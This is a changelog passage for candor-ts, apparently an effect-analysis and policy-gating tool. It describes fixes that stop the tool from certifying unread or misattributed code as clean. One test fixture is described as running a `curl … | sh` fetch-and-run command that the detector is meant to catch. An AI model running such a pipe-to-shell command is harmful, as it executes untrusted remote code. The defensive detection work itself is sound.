  transport. The one case where the caveat still stands ALONE is `candor_show` for a name the report
  does not contain: `Q.show`'s guard REFUSES the query, so there is no result to return — which is
  not the same thing as one being withheld.

  GATES: npm test (1535 + 152 MCP + 96 LSP + 16 watch + probe + fuzz, 0 failed); ci/self-gate.sh OK.
  Conformance was NOT run — candor-spec is under concurrent edit.

- ⚠ **A verdict row could not say WHICH unit it was about — the ⟨0.32⟩ identity clause, closed.**
  SPEC §2: *"a verdict row MUST carry enough identity for a consumer to tell two units apart… the sort
  key MUST include that identity."* MEASURED, `gate --report` over two reports whose members both define
  `go` and both violate `deny Exec` — two BYTE-IDENTICAL rows:

  ```
  { "rule": "AS-EFF-006", "fn": "go", "effects": ["Exec"], "detail": "`go` performs { Exec } …" },
  { "rule": "AS-EFF-006", "fn": "go", "effects": ["Exec"], "detail": "`go` performs { Exec } …" }
  ```

  A reader cannot tell two broken members from one listed twice, and a consumer that fingerprints on
  name alone — candor's own SARIF action did — hides one finding behind the other.

  **`hash` BESIDE `fn`, never instead of it.** §2.2 already binds a consumer to join a verdict row back
  to its report entry BY HASH, so a row that omits it forces exactly the name join that clause forbids;
  and the NAME is what a policy scope matches, so substituting the qualified form would silently stop
  every scoped rule matching — a false green introduced by fixing a false green. **In this engine the
  identity is the PAIR**, and that is not a weaker port: a `hash` here is `<package>#<local tail>` and is
  measurably not unique (13 shared by ≥2 distinct `fn`s in hono alone), which is why `reportUnits` keys
  by `hash` REFINED BY `fn`. A row carries the module-qualified `fn` and the package-qualified `hash`,
  and the pair is what tells two units apart.

  **AND `forbid`'S VIOLATOR IS TYPICALLY PURE**, which is where the first cut of this got it wrong. A
  function that merely CALLS across a layer performs nothing, so it has NO REPORT ENTRY — and an
  identity derived from the entry list cannot see it. MEASURED: the AS-EFF-009 row for exactly that
  shape came out with no `hash` here while candor-rust, candor-java and candor-swift all emitted one,
  because they build it from the scan's own name table. `scan.mjs` now passes `unitHash` over `fns`,
  which holds every function including the pure ones; the entry-list fallback stays for the callers with
  no such table (MCP, LSP, the unit tests).

  **AND THE SORT KEY IS HALF THE CLAUSE.** `(rule, detail)` ties on the twins — `detail` is rendered
  from the NAME — and §3.3.1 makes the document's ORDER part of the byte-equality between
  `scan --policy` and `gate --report`. This engine had **no sort at all** on either route: order was
  `functions`-array order crossed with policy-rule order, which agrees between the routes only for as
  long as the report is written in the order the scan discovered. `sortViolations` is one definition,
  called from both assembly sites, keyed `(rule, detail, hash)` and compared with `<`/`>` (⟨0.24⟩
  §3.3.1: locale-INDEPENDENT).

  **NOT ADDITIVE, stated plainly:** a new key on the violation record means a verdict document is no
  longer byte-identical to a pre-⟨0.32⟩ one. Unavoidable — the MUST is that the row carry identity, and
  no arrangement of the four existing keys does. Everything that can be additive is: every pre-existing
  key keeps its name, position and value, and `hash` is OMITTED when the producer has none to give (a
  hand-authored report, which §3.1 says this route serves) — ⟨0.26⟩'s *cannot answer*, never a
  fabricated id. Route byte-equality re-measured on a real scan-then-gate pipeline: identical.
  Conformance PART 68 pins it four-way; its `rev` control re-lays the same two reports under swapped
  file stems, so an engine ordering by the discovery walk fails where one ordering by identity passes.

- **`tour` said "nothing hidden" over a class the scan never opened — the ⟨0.32⟩ descriptive hedge,
  ruled and closed four-way.** Over a report whose `excluded` names a class with `peeked: false`, this
  engine, candor-rust and candor-swift printed *"candor: nothing hidden — every effect sits where its
  name says it should"* at exit 0, while candor-java hedged and named the class. **candor-java was
  right, and the ruling is now in a comment in all four engines so it is not re-litigated.**

  **IT IS A DISCLOSURE, NOT A VERDICT** — `tour` answers no `ok` and has no exit-code obligation, so
  ⟨0.24⟩'s advisory-verb pessimism MUST does not reach it and the exit code is unchanged. What reaches
  it is §2 ⟨0.28⟩ (*"any verb whose output could be read as a negative finding about the code — a
  verdict, an empty result set, or a zero count"*) and §3.1 ⟨0.18⟩, which already forbids **that exact
  sentence** over a ≥⅓-Unknown graph. An unread exclusion class is the same ignorance by another route,
  and the ⅓ threshold structurally cannot see it: an unread unit contributes no entry, so it moves
  neither the numerator nor the denominator.

  **THE ARGUMENT THIS FILE USED TO CARRY WAS THE WRONG WAY ROUND**: *"the verbs `mustHedge` serves carry
  no policy, so there is nothing to condition it on."* The condition ⟨0.32⟩ states is the QUESTION IN
  FORCE, and a verb with no policy is not asking a NARROWER question than `deny Exec` — it is asking the
  widest one there is. The two verbs that DO carry a policy still read `unread` directly for their exit
  code, so `fix-gate`/`unverified --strict` are untouched.

  Two disclosure defects fell out of wiring it: the note's head clause was built from the three MANIFEST
  rows alone, so a report whose ONLY cause was `outOfScope` or an unread class produced
  `⚠ INCOMPLETE — the report(s) under this locator ,` — a hedge that names nothing, which is the deleted
  disclosure arriving inside the disclosure (candor-rust and candor-java each measured the same line on
  the same rung); and the tail sentence would have claimed `gate --report` exits 2 with no policy in
  force to say it under. Both causes now have a sentence, and the unread cause has its own tail.

- **⟨0.32⟩ …and there were FIVE routes, not four: the EDITOR showed a clean file over code nothing had
  read.** The entry below is titled *four routes, one rule*. `lsp.mjs` had zero occurrences of
  `excluded`, `peeked` or `unread`, and it is the server `integrations/vscode` and the JetBrains plugin
  BOTH BUNDLE — so this was the shipped editor experience, on the surface with the fewest ways to notice
  it. MEASURED over one report (a `dist/shipped.js` running `curl … | sh` that the no-policy scan never
  opened) and one discovered `deny Exec`:

  ```
  CLI  gate --report      exit 2, names the unread class
  MCP  candor_gate        {ok:false, incomplete:true, unread:[…]}
  LSP                     publishes [] — no diagnostic, no logMessage, no showMessage
  ```

  A control run with an IN-SCOPE `execSync` squiggles correctly, so the silence was specific to the
  unread-code cause and not a broken fixture. The file argued against itself: four lines above the code
  that returns `[]`, its ⟨0.24⟩ judged-nothing hedge says *"an empty editor reads as 'the gate is
  green'"*.

  ALL THREE INCOMPLETENESS CAUSES, not just the one this rung is named for — measurement showed the
  route equally silent on ⟨0.21⟩ `unanalyzed` and ⟨0.30⟩ `outOfScope`, which are one `gincomplete`
  disjunction on the CLI gate and one `incomplete` on the MCP tool. Carrying one of three would have
  left the same defect in the same function for the next audit to find. The condition is read off the
  same `reportCompleteness` value every other route reads and applied once: `unread` gated on
  `pol.deny.length` (`pure` rides that vector, so a `pure`-only policy still arms it), the other two
  unconditional, each cause NAMED ONLY WHEN IT FIRED.

  THE CHANNEL, argued rather than assumed. This surface has no exit code and no verdict document, so the
  rung collapses onto messages. `window/logMessage` carries the detail and the repair, as every other
  hedge in the file does. A `window/showMessage` rides WITH it because ⟨0.32⟩ is EXIT-BEARING on all
  four other routes, where ⟨0.24⟩'s judged-nothing hedge deliberately is not (`gate --report` exits 0
  over a judged-nothing report) — putting the louder cause on the quieter channel would invert an
  ordering the rest of the package agrees on. **No diagnostic is drawn**: there is no source range for a
  file the scan never opened, so the only line available is line 0 of whatever document happens to be
  open, and a squiggle there would attribute the hole to an innocent file, in every mapped language, on
  every open. Both messages are `warnOnce`-deduped on a text that is a function of the policy and the
  report, not of the edit.

- **⟨0.30⟩/⟨0.32⟩ …and a SIXTH: the MCP `candor_unverified` tool answered `{ok:true, unverified:[]}`
  where `candor_gate` IN THE SAME PROCESS answered `incomplete`.** Found by sweeping the route inventory
  rather than assuming it. ⟨0.32⟩ carried both scope causes into the CLI's `unverified`/`fix-gate` and
  into the MCP `candor_gate`, and left this tool on the ⟨0.24⟩ four-argument `advisoryAnswer` call — the
  sibling-route habit inside a single file. Over the same bytes the CLI sibling `unverified --strict`
  omitted `ok`, named `unread` and exited 2. ⟨0.24⟩'s MUST is unchanged and binds every channel a verb
  answers on: an advisory verb may be LESS certain than the gate, NEVER MORE.

- **⚠ ⟨0.32⟩ The unread-code rule reached only the SCAN route — `gate --report` certified code nobody
  had opened.** ⟨0.32⟩'s central rule is that a class this scan did not READ makes the verdict
  INCOMPLETE. It shipped in `scan.mjs` and nowhere else, so the shape this tool is actually deployed in —
  scan in CI, gate the artifact later — kept answering green. MEASURED at `396d6f4`, one tree whose
  excluded `dist/shipped.js` runs `execSync`:

  ```
  candor-ts <tree> --policy 'deny Exec'                  exit 2, names the excluded fn's Exec
  candor-ts <tree> --out N                                 (no policy)
  query.mjs gate --report N --policy 'deny Exec'         exit 0, ok: true, NO disclosure
  ```

  THE RULE, now stated once and applied on every route: a class the producing scan did not READ licenses
  nothing, and whether that matters is decided by the policy applied NOW, not by the producer's history.
  `peeked: false` has two causes — *opened it and failed* and *never asked* — and from a report they are
  indistinguishable, because they leave the identical hole: those files' effects are absent from
  `functions` because nothing looked, and ⟨0.21⟩ licenses a purity claim only over units the scan judged.
  The carve-out is about the QUESTION (only a `deny`/`pure` rule's answer depends on code outside the
  scan's scope), and it is applied ONCE to the value, never at the exit arm — the same list feeds
  `incomplete`/`ok` in the document and the exit code, and a condition on one of them lets the two
  disagree. `excluded` joins the strictly-read §2 keys: present-but-unparseable is a refusal NAMING the
  key, never coerced to "this scan excluded nothing" (and `"peeked": "no"` is TRUTHY in this language, so
  an unchecked read turns an unread class into a peeked one).

  FOUND BESIDE IT, three more routes with the same hole. (a) The scan route keyed `unreadClasses` on
  *the peek SUCCEEDED* rather than *the peek was ASKED FOR*: export a `CANDOR_POLICY` naming a file that
  does not exist and the peek child — which inherits the environment — dies on its own unreadable-policy
  refusal, every class publishes `peeked: false`, and the scan said `policy ✓` at exit 0 over code
  nothing had opened. (b) The MCP `candor_gate` tool carried NEITHER the ⟨0.30⟩ `outOfScope` cause nor
  this one, so the agent channel answered `{ok: true, violations: []}` where the CLI exits 2; it now
  names which of the three causes fired. (c) `fix-gate --strict` and `unverified --strict` printed
  `{"ok": true, …: []}` **at exit 2** over a report carrying `outOfScope` — the exit had obeyed §3.2's
  *never MORE certain than the gate* since ⟨0.30⟩ and the document never did.

  MEASURED, 363 real packages × `deny Exec`/`Net`/`Fs` = 1,089 pairs, both routes, before and after
  (26 before-rows are excluded: their gate process died under the harness's own load and left an
  arm-stamp document, which is contamination, not a verdict):

  · **564 of 1,063 pairs newly refuse** — 206 of 363 packages — because gating a report produced
    WITHOUT a policy now fails closed on any tree with a test file, a `.d.ts` or a `dist/`. That is the
    rung, not a side effect: the repair is one flag and the message names it. Hand-checked
    (`json-schema-traverse`, `fast-json-stable-stringify`, `word-wrap`): every newly-named class is real
    files the no-policy scan never opened, and re-scanning WITH the policy flips it to `peeked: true` and
    a definite answer.
  · **0 newly refusing on the policy-produced report** — the route whose producer WAS asked is unmoved.
  · **0 byte-equality failures** before or after: the scan's `--gate-json` and `gate --report`'s over the
    same report stay byte-equal on all 1,089.
  · **0 over-charges** (refusing with nothing unread) and **0 under-reports** (exit 0 with an unread
    class named in the report). **0 violations lost**: all 86 scan-route exit-1 pairs still exit 1, and a
    real violation still dominates INCOMPLETE.
  · The scan route's exit distribution is IDENTICAL before and after (959/86/44) — the peek-was-asked
    predicate costs nothing on a corpus where no peek dies.

- **⚠ ⟨0.32⟩ A node-core member this engine has not reviewed is `Unknown`, never pure — and a
  constructor is attributed to the class you wrote, not to the base it inherits from.** Two silent false
  all-clears, one classifier surface.

  MEASURED, `deny Fs`, with a control in the same file: `readIt(p) { return new fs.ReadStream(p); }` was
  **absent from `functions` entirely** — under SPEC §2 rule 3 a positive purity claim — with no
  `Unknown`, at exit 0 and `ok: true`, while the sibling `fs.readFileSync(p)` reported `Fs` correctly.
  `analyzed: 3`, so the file was read and the unit was minted; the engine looked at a filesystem open and
  said nothing. The mechanism is not the one the symptom suggests: κ's `fs` rule is WHOLE-MODULE and
  would have charged `Fs` for any member including the synthesized `new`, but `fs.ReadStream` declares no
  constructor of its own, so `getResolvedSignature()` resolved to `stream.Readable`'s constructor in
  `stream.d.ts` and the module was read off the base's file. `new http.ClientRequest(o)` was `Net`
  correctly for the mirror-image reason — `ClientRequest` DOES declare its own constructor — so the vein
  was inconsistent rather than absent, which is why hand-written fixtures never produced it. The class
  now comes from the `new` expression, and κ is re-keyed onto the class's own module when the
  constructor's module answered nothing (a hole-filler; it never overrides a rule that fired).

  The second half is the posture underneath it, written at the coverage-ledger site as "an unlisted
  builtin (path, util) is known-pure, not blind". True of `path` and `util`; false of
  `v8.writeHeapSnapshot()` (writes a heap dump), `inspector.open()` (binds a port), `process.dlopen()`
  (loads native code), `process.chdir()`, `repl.start()` and `new worker_threads.Worker(file)` — all six
  silent-pure. A limitation written as a comment reads as considered, which is what kept it unmeasured.
  Node core is finite, so the floor is a **denylist**: every builtin's export surface is reviewed
  (`NODE_CORE_REVIEWED`), and a member neither classified by κ nor named there is
  `Unknown[native:<module>.<member>]`. Forgetting an entry now over-charges instead of under-reporting,
  and an API node adds next year fails closed. Newly modelled on the way through:
  `v8.writeHeapSnapshot`/`takeCoverage`/`stopCoverage` → `Fs`, `inspector.open` → `Net`,
  `process.loadEnvFile`/`process.report.writeReport` → `Fs`, `process.getuid`/`getgid`/… → `Env` (the
  `os.userInfo` precedent), `os.networkInterfaces` → `Env`, `util.debuglog`/`debug` → `Env` (they read
  `$NODE_DEBUG`), `module.enableCompileCache`/`flushCompileCache`/`getCompileCacheDir` → `Fs`.

  **The controls are the deliverable**, because "unmodelled ⇒ Unknown" is trivially achievable by making
  everything Unknown, and re-keying `new` is trivially achievable by charging every construction. Pinned
  PURE in the same test block: `path.join`, `path.resolve`, `os.platform`, `crypto.createHash().digest()`,
  `util.format`, `util.inspect`, `zlib.gzipSync`, `new EventEmitter()`, `new stream.PassThrough()`,
  `new URL()`, `Buffer.from`, `JSON.stringify`, `process.cwd()`, `process.memoryUsage()`,
  `new http.Agent()`, `new net.Server()`, `net.isIP()`, and a USER-DEFINED `class ReadStream` that does
  nothing. Three of the entries were earned rather than guessed: the corpus round found the floor
  re-charging `process.stdout.write`/`process.stdin.on` as `Unknown[native:net.write]` — the fabricated
  `Net` the std-stream carve-out exists to remove, reintroduced under another name by a fix in the other
  direction — so a classifier that DECIDED a call is pure is now distinguished from one that failed to
  answer; it charged 410 ordinary CJS `require()` calls across 51 of 85 packages, an `Unknown` over
  evidence the engine holds; and the SELF-GATE caught `process.kill(process.pid, sig)` in this repo's own
  `scratch.mjs` coming back as `Exec`, which would make `deny Exec` mean something other than "can this
  run a program". `kill`, `chdir` and `umask` are therefore in neither list and land on the honest floor.

  CORPUS REGRESSION, 85 real packages × `deny Fs`/`Net`/`Exec`/`Unknown` = 340 pairs, before and after:
  **1 exit-code flip** (`@humanfs/node`, `deny Unknown` 0 → 2, and that is the census fix below, not this
  one), Unknown-bearing functions **3324 → 3324** — no flood — and exactly **two** new `native:` findings,
  both hand-verified true positives: eslint's `workerExecutor` really does `new Worker(workerURL)`, and
  cross-spawn's `resolveCommandAttempt` really does `process.chdir(parsed.options.cwd)`. isexe gained
  `Env` on three functions because `checkMode` calls `process.getuid()`. Scan wall-clock +6.6%.

- **⚠ ⟨0.32⟩ The `excluded` census walks what the analysis walk walks — `dist/`, `build/`, `out/`,
  `coverage/` and dot-directories are no longer invisible.** MEASURED on byte-identical code under one
  policy (`deny Exec`), differing only in the directory name:

  ```
  lib/shipped.js   → exit 2, excluded: [{class: "outside-the-tsconfig-program", count: 1}],
                     outOfScope: [{fn: "run", effects: ["Exec"]}]
  dist/shipped.js  → exit 0, policy ✓, excluded: []
  ```

  The ⟨0.29⟩ census carried its own skip list that nothing upstream shares, so the two halves of one
  report disagreed about which files exist. `excluded: []` is not silence — ⟨0.27⟩ makes zero-match a
  positive statement and ⟨0.30⟩/⟨0.32⟩ build the INCOMPLETE verdict on top of it — so a census that
  under-reports does not omit a note, it disarms the rung that consumes it. 121 of 744 packages in a
  corpus draw ship their only readable source under such a directory, and it fires on this project's own
  VS Code extension: `dist/extension.cjs` carries `child_process`, and the scan now names two findings in
  it that it previously did not count at all. `node_modules` and `.git` still skip, which is AGREEMENT
  rather than an exception — the analysis walk skips `node_modules` too, via `isTestPath`.

  A `dist/` that is the build output of an already-analysed `src/` is DISCLOSED, deliberately: candor has
  no build provenance, so nothing proves the built file is the compiled image of the source rather than a
  stale artifact or a bundle that pulled in an extra import, and the shipped artifact is what runs at
  install and import time. It does not double-count (`analyzed.count` is the units this scan JUDGED, and
  is byte-identical with and without the directory) and it does not refuse spuriously (a REAL violation
  in `src/` still exits 1 naming the function — certain beats unevaluable). Both are pinned as controls.

- **⚠ ⟨0.32⟩ A sibling report can no longer answer for another member (SPEC §2.2).** `gate --report` over
  one member of a multi-report prefix REFUSED a class-scoped `deny` at exit 2, and gating that same member
  beside an unrelated sibling exited 0 with `policy ✓` — a false green produced by ADDING a report. §2.2
  has always required a consumer to join by `hash` and never by bare `fn` ("names may legitimately repeat
  across packages"); this engine joined by `fn`, so two distinct functions sharing a name merged into one
  unit and the unanswerable `Unknown` of one borrowed the other's reason class. Union is safe for EFFECTS
  and unsafe for REASONS: adding an effect can only add violations, while adding a reason turns "I cannot
  say" into "I checked, it's fine".

  The merge now keys by `hash` REFINED BY `fn` rather than by `hash` alone, because this engine's hash is
  `<package>#<local tail>` and is not unique — on hono's sources 13 hashes are shared by two or more
  distinct `fn`s — so bare-`hash` keying would have reopened the same borrowing inside a single report.
  Call EDGES resolve through the same identity: a callee resolves against its own package first, then
  against a unique declarer, and an AMBIGUOUS name contributes `Unknown[dispatch]` at the caller rather
  than vanishing (dropping it silently is a second route to the same false green). Policy scopes and the
  verdict's `fn` remain the NAME, so `scan --policy` / `gate --report` byte-equality is unchanged.

  Ordinary verdicts do not move: zod, hono, got and execa gate byte-identically before and after across
  gate, `--gate-json`, `unverified`, `--class` and `fix-gate`. On a multi-report prefix the violation set
  is identical and the only change is ten rows losing a `setup` reason class they had borrowed from
  another package's same-named module.

- **⟨0.32⟩ A refusal records itself beside the reports it would have written.** A run given no `--out`
  writes to its default prefix, and a refusal left whatever the last successful run put there readable as
  current — `gate --report <tree>` answering `policy ✓` at exit 0 off the previous run's bytes. The
  refusal now writes `<prefix>.refused.json`, which overwrites nothing; `gate --report` consults it and
  declines to certify; a completing run removes it.

  Written during argv parsing, the earliest moment the prefix is known — which is the whole reason a
  marker beats arming the prefix, since arming that early is the measured data loss (this engine's own
  first ⟨0.28⟩ armer left candor-rust's committed report dirty). The first version of this port latched
  the prefix downstream and produced no marker on exactly the argv-death case it exists for.

  `.refused.json` joins the reserved segment set: `isReport` discriminates by name, so without it a
  prefix whose only sibling was a marker passed the existence check and loaded zero functions — the
  authoritative-empty silent under-report that predicate exists to prevent.

## [0.31.0] — 2026-08-20

- **⚠ A single-file target of a kind this engine cannot read was certified GREEN.** `candor-ts notes.txt
  --policy p` printed `policy ✓` and exited 0 with `ok: true` over a file it never parsed — the compiler
  dropped it silently and the "no sources" predicate never fired, because the name was in the list. rust,
  java and swift all refuse the same input. That is the §3.3 ⟨0.31⟩ unevaluable-target cause answered
  green by the release that introduces it: a typo'd path in CI that happens to name a file was a
  permanent pass. The single-file branch now applies the same admission rule as the directory walk, which
  is where that rule already lived.

- **An excluded file this engine cannot READ no longer claims to have been peeked.** With a policy
  denying `Fs`, a readable excluded file exits 2 and names the function; `chmod 000` on that one file and
  the same tree exited 0 with `peeked: true` and an empty `outOfScope` — byte-identical to a clean peek,
  with readability the only difference. The child's TypeScript program drops an unreadable file with no
  diagnostic, so the existing accounting never saw it. The parent now checks the premise it is in a
  position to check, and the class withdraws its completeness claim, which is what candor-rust already
  answered on the same shape.

- **`outOfScope` locators: the third copy of the lookup, and the reason suffix-matching was wrong.** A
  previous entry said two copies became one; there were three, and the survivor drove class attribution
  for `peeked` — worse in kind than a mislabelled locator. All three now share one resolver, and it
  RESOLVES rather than matches: the peek child reports locations relative to its own temp root, so they
  are resolved against that root and relativised back to the scan root. Suffix-matching was defeated by a
  project directory named `app` holding both `x.test.ts` and `app/x.test.ts` — the root file's absolute
  path genuinely ends with the nested file's relative path, on a segment boundary, and is the longer
  match. Suffix and basename survive only as fallbacks, the basename one only when unambiguous.

- **A refusal writes its reason to a `--gate-json` FILE sink.** Only stream sinks got it, so a run
  refusing with `--gate-json g.json` left the arming stub — "the run failed, crashed or was killed" —
  describing a deliberate refusal as a crash. It replaces only a document this run itself armed: writing
  to the sink path directly bypassed ⟨0.28⟩'s guard that arming must never destroy the source it is
  about to scan, which six ⟨0.28⟩ rows caught. Refusals now also name a remedy, per §3.3(d).

- **⚠ `outOfScope` named the wrong file when two excluded files shared a basename.** MEASURED with
  `src/one/dup.test.ts` and `src/two/dup.test.ts`: `fn_two` was disclosed at `src/one/dup.test.ts`. The
  lookup read `find(e => loc.endsWith(e.path) || loc.endsWith(basename(e.path)))` — the `||` inside a
  single `.find`, so a basename match on an earlier entry beat a full-path match on a later one.

  Nothing was hidden: both functions were reported, with the right effects and class. But the report
  asserted a function was in a file it is not in, and an operator following that locator lands on a
  different function or on nothing. candor-rust and candor-swift both name each function's own file here;
  candor-java's locator is the jar, with the qualified name disambiguating.

  Two passes now, and the order is the point: a full relative-path suffix match across every entry first
  (longest wins), then the basename, and only when it names exactly one excluded file. If it is still
  ambiguous the lookup returns nothing and the child's own absolute path is reported instead — an
  ugly-but-true locator is a better answer than a tidy false one, and the basename fallback exists only
  because the peek's child scan runs under a temp-directory tsconfig. The two copies of this lookup are
  now one.

  Same-basename files are not a corner case: `index.ts`, `mod.ts` and `i.test.ts` repeat in every
  monorepo, which is where this was found.

- **A refusal produces no report — fixing a document/exit disagreement introduced by the entry below.**
  The no-sources fix let the clean case fall through to a normal ending and exit 2 from an arm *after* the
  verdict was written: the process exited 2 while `--gate-json` said `ok: true`, and `gate --report` over
  the report it left behind answered 0. Exit code right, document green, and a machine consumer reads the
  document. §3.1's byte-equality is quantified over *"any report a scan produced"*, so the only safe
  refusal is one that produces no report at all — once an envelope exists the scan route owns the gate
  route's answer over it. The refusal now happens straight after the peek, before any envelope: a peek
  that names something reports it (`ok:false, incomplete:true`, and `gate --report` reaches the same 2), a
  peek that names nothing refuses (`ok:false, refused:true`, no report). Found by two independent
  reviewers on the published-artifact review, and pinned four-way by conformance PART 56.

- **⟨0.31⟩ `netPartners` — the ambient config that moved a verdict is named in it.** MEASURED: under
  `deny Net[unknown-host]`, a call to `partner.example` exits **1**; adding `net-partner partner.example`
  to `.candor/config` exits **0** with `ok: true` — and nothing in the verdict named the file, its path,
  or the host. An operator reading that green could not tell an ambient file turned a red into it. That is
  the failure §3.1's `policyVocabulary` already refuses for `unknown-alias`, whose argument reaches this
  key and whose MUST did not.

  The report now carries `netPartners: { config, hosts }` — which config declared partners, and which of
  them actually **participated**. The verdict carries the list of those records on **both** routes.

  Three things the reverted first attempt got wrong, each closed structurally rather than by care:
  *anchoring* — it is self-contained, never folded into `policyVocabulary`, because that anchors at the
  policy file's directory while `net-partner` anchors at the target and one key naming one source would
  be lying about two; *normalisation* — `partnerFor` is now the single matcher and `netDestClass` calls
  it, so the disclosure asks the same function the decision asks (the first attempt re-matched, and
  `partner.example:443` never equalled `partner.example`, so it came back silently empty on every real
  run); *§3.1 byte-equality* — the provenance lives in the REPORT, so `gate --report`, which has no target
  to anchor at, copies the producer's record verbatim instead of recomputing. Both routes read one source
  and agree by construction. Verified byte-equal.

  Additive: a project declaring no partners, or declaring one that never matched, is byte-identical to a
  pre-rung report — a declaration that changed nothing is not provenance.

- **⚠ R54 — an fd/stream write reached through a helper is no longer charged `Net`.** `process.stdout` is
  typed `tty.WriteStream`, which EXTENDS `net.Socket`, so `.write` resolved into the net cluster's typings
  and the whole-module Net rule painted it. The carve-out matched the receiver's TEXT
  (`process.stdout.…`), so one level of indirection defeated it:

      const pick = fd => (fd === 1 ? process.stdout : createWriteStream("", {fd}));
      pick(3).write("hello");        // was: Net, netClass unknown-host. There is no socket.

  Measured on execa in the ⟨0.30⟩ blast-radius sweep: **six test fixtures charged `performs Net`** — 2 of
  the 31 verdict flips, and the only two of that sweep that were not genuine. execa performs no network;
  A/B on its real source goes from exit 2 to `policy ✓`.

  The decision is now made from the receiver's TYPE, as a **denylist**: `Net` is suppressed only when
  EVERY constituent is a proven non-network stream class (`tty`/`fs` `WriteStream`/`ReadStream`, declared
  in @types/node's own typings). An unknown constituent, an `any`, a project class of the same name, or a
  real `net.Socket` all KEEP the charge — the failure direction is an over-report, never a false
  all-clear. `stream.Writable`/`Readable` are deliberately EXCLUDED: a real `net.Socket` IS a
  `stream.Duplex` and satisfies them. Scoped to `Net` alone, so the `Fs` an `fs.WriteStream` legitimately
  carries is untouched. Six regression cases, three of them under-report controls written before the fix.

- **`publish.yml` no longer re-runs the full battery over bytes ci.yml just tested.** `release.sh`
  cannot tag until release-preflight `[10]` sees CI green on HEAD, so by the time the tag fires, ci.yml
  has already run `npm test` on that exact SHA — and more besides. Repeating it cost **12 minutes on the
  0.30.0 cut**, and that sat on the release's critical path: the cross-repo pin bump cannot be pushed
  until npm carries the package, because the pins start the IDE jobs that install it. The battery is now
  skipped only when a SUCCESSFUL ci.yml run exists for the same commit — no run, a failed run, an API
  hiccup or a `workflow_dispatch` on an untested commit all run it. The guard can only ever cost a
  duplicate run, never a skipped one.

## [0.30.0] — 2026-08-19

- **Two published bins crashed on startup, and had since 0.29.0.** `candor-ts-sensitivity` and
  `candor-ts-transitive-recall` are declared bins and were in the published `files`, but the
  `scratch.mjs` they both import was NOT — so `npm i -g candor-ts` installed two commands that died
  with `ERR_MODULE_NOT_FOUND`. Verified by executing every declared bin out of a real `npm pack`
  tarball with dependencies installed; all eight now run. Found in a pre-publish audit, one release
  after the import landed.

- **Spec floor 0.30.** The declaration this build emits as `candor.spec` moves with the family; see
  candor-spec's changelog for the rung.

### ⚠ ⟨0.30⟩ VERDICT-AFFECTING — a gate that was GREEN can now exit 2

**What changed.** When a policy is configured, candor "peeks": it reads the files the scan itself
excluded (test files, build scripts, archives under the root, files outside the build's program) and
reports any that perform an effect the policy DENIES. Until now that block was disclosure only — ⟨0.29⟩
required the exit code to stay exactly what it would have been without it. **It no longer does.** A
non-empty `outOfScope` now makes the verdict `ok: false`, `incomplete: true`, **exit 2**.

**Why.** The ⟨0.29⟩ rule assumed the peek surfaces UNCERTAINTY, which a gate may reasonably decline to
act on. Measured on published 0.29.1, it does not: it resolves a CONCRETE denied effect and names the
function. Under `deny Net`, `axios` had **37 functions the engine had concluded perform Net** — printed,
per function — and still exited 0 with `policy ✓`. (`axios` ships 5 real `.ts` files, every one a type
test, against 160 `.js` implementation files.) Also measured: `node-fetch` 15, `ky` 9, `execa` 9, `zx` 3,
`ofetch` 1. An engine that concludes a function performs the denied effect, prints that conclusion, and
then certifies the tree is committing the cardinal sin holding its own evidence.

**Exit 2, not exit 1.** These functions are never reported as `violations` and never appear in
`functions`: the gate did not JUDGE them, so claiming a violation would be false in the other direction.
Exit 2 says *I could not see enough of this tree to answer*, reusing the `{ok:false, incomplete:true}`
vocabulary ⟨0.21⟩ already defines. A real violation (exit 1) still dominates.

**What does NOT change.** The block is bounded to effects your policy DENIES, so the trigger is never
"you excluded something" but "you excluded something that does the thing you forbade". Across 27 real
packages this flips 6 and leaves 14 green — every one of those with an empty peek, because the scan read
them in full. **Measured more broadly since:** across 37 real projects and 4 realistic policies
(`deny Net`/`Exec`/`Fs`, `pure`), **16 flip at least one gate**; of 96 gates green under 0.29.1, **31 now
exit 2**. Verified by reading the named code, **29 of those 31 are genuine** — serde's `build.rs` running
`rustc`, clap's completion tests spawning shells, alamofire launching `/usr/bin/leaks`, axios's 160 unread
`.js` files. **Jar and class-directory targets are unaffected**: java flipped 0 of 14, because there is
nothing under such a root to peek. A present-and-empty `outOfScope` stays exit 0. A report produced with NO policy has no
`outOfScope` key at all, and gating it stays exit 0, so pre-⟨0.30⟩ reports are unaffected on contact.

**If this turns your gate red.** Read the `⚠` lines: each names a function, its file, and the effect.
The verdict document carries the same list under `outOfScope` for machine consumers. Then one of:

- **Bring the files into the scan** so the gate judges them properly — `--include-tests` (rust) or
  `--allow-js` (ts). Expect the truth rather than a pass: axios under `--allow-js` exits 1 with 27
  genuine violations. **There is no flag for every class**: nothing brings a rust `build.rs`, a swift
  harness target, or a **ts test file** into scope — candor-ts filters test paths unconditionally and
  has no `--include-tests` — so those need one of the options below.
- **Scope the rule** so it does not reach the excluded code (`deny Exec src`) — measured working on rust
  and swift for exactly the build-script and test-target cases above.
- **Address the effect**, which is the point of the gate.

**There is no opt-out.** No flag, environment variable or config key restores the ⟨0.29⟩ behaviour. The
rung is a decision about what a green gate means, and a halfway setting would be a second meaning. If you
are not ready, the escape is the engine pin — do not upgrade yet.

**A known over-charge, stated rather than discovered.** A write to a stream or file descriptor reached
through a helper can be charged `Net`, because `tty.WriteStream` extends `net.Socket`. It accounts for 2
of the 31 measured flips (execa under `deny Net`). It predates this rung — ⟨0.30⟩ only makes it
verdict-bearing — and it is a classifier fix with its own risk, so it is being made separately rather
than folded into a release.

**The finding states what candor CONCLUDED, not what is true.** The reason string reads *"candor's
analysis reaches this effect"*, not *"the effect is real"*. For 29 of the 31 measured flips the stronger
wording would have been accurate; for the 2 above it would not, and this family rates a FALSE disclosure
worse than a missing one. A finding that asserts ground truth makes a claim the analysis cannot support.
No verdict changes, and the `did NOT judge` phrase PART 48 pins is untouched.

### Fixed — found by an adversarial review of the rung above, before release

- **A corrupt `outOfScope` key failed OPEN.** A present-but-malformed key was coerced to nothing, so
  `gate --report` answered exit 0 / `ok: true` over a report whose peek had resolved a denied effect —
  the exact fail-open coercion the strict read exists to prevent. It now refuses (exit 2), naming the key.
- **The peek used the GATE'S OWN matcher.** It had flattened the policy into a set of effect NAMES,
  which discards `Net[known-partner]`-style destination classes and rule scopes, and reads `pure` — a
  deny rule with an empty effect list meaning *every effect except Unknown* — as denying NOTHING. So the
  strictest policy silently disarmed the rung (exit 0 where `deny Exec` exits 2 on the same tree), while
  a class-filtered rule fired on hosts it does not deny. Both directions are gone.
- **`unverified --strict` and `fix-gate --strict` follow the gate.** They answered clean at exit 0 over a
